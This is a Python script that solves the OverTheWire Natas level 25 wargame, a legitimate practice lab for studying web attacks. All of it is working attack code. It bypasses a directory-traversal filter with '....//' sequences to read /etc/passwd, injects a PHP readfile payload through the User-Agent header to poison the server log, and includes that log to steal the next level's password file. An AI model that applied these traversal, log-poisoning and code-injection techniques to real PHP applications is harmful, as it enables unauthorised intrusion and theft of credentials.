import requests

URL = "http://natas25.natas.labs.overthewire.org"
AUTH = ("natas25", "<password>")
PAYLOAD ="<?php readfile('/etc/natas_webpass/natas26'); ?>"
DIR_BYPASS = "....//"

def check_web_root():
    response = requests.get(URL, auth=AUTH, params={"lang": f"{DIR_BYPASS * 5}etc/passwd"})
    print(response.text)

def get_password():
    # poison the log
    response = requests.get(url=URL, auth=AUTH, headers={"User-Agent": PAYLOAD}, params={"lang": "natas_webpass"})
    session_id = response.cookies.get_dict()['PHPSESSID']

    LOG_PATH = f"{DIR_BYPASS*5}var/www/natas/natas25/logs/natas25_{session_id}.log"
    response = requests.get(url=URL, auth=AUTH, params={"lang": LOG_PATH})
    print(response.text)

get_password()